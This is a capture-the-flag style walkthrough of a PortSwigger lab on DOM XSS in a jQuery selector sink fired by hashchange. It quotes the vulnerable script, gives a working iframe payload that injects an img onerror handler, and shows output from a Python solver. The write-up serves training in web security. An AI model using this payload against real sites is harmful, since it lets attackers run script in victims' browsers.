# Lab: DOM XSS in jQuery selector sink using a hashchange event

### Instructions

This lab contains a DOM-based cross-site scripting vulnerability on the home page. It uses jQuery's `$()` selector function to auto-scroll to a given post, whose title is passed via the `location.hash` property.

To solve the lab, deliver an exploit to the victim that calls the `print()` function in their browser. 

### Solution

Looking at the page source on the main site we notice the following code:

```js
<script>
    $(window).on('hashchange', function(){
        var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
        if (post) post.get(0).scrollIntoView();
    });
</script>
```

This is a small jQuery script that automatically scrolls a webpage to a blog post heading when the URL's hash (fragment) changes

This is interesting to us because it inserts URL-controlled data directly into a jQuery selector.

Let's go to the exploit server and create a malicious `iframe`:

```
<iframe src="https://0ae700530475d3c480250d8b009e001f.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

We can then deliver this to the victim, which calls `print()` and marks the lab as solved.

### Python Solution

See `xss_06.py`.

```┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_06_dom_xss_in_jquery_selector_sink_using_a_hashchange_event]
└─$ python xss_06.py https://0aa400e503cdf35f80f926c1006600c6.web-security-academy.net/
[+] Found exploit server: https://exploit-0a3000fe032ff320809a25a2010000e0.exploit-server.net
[+] Stored exploit
[+] Lab solved!
```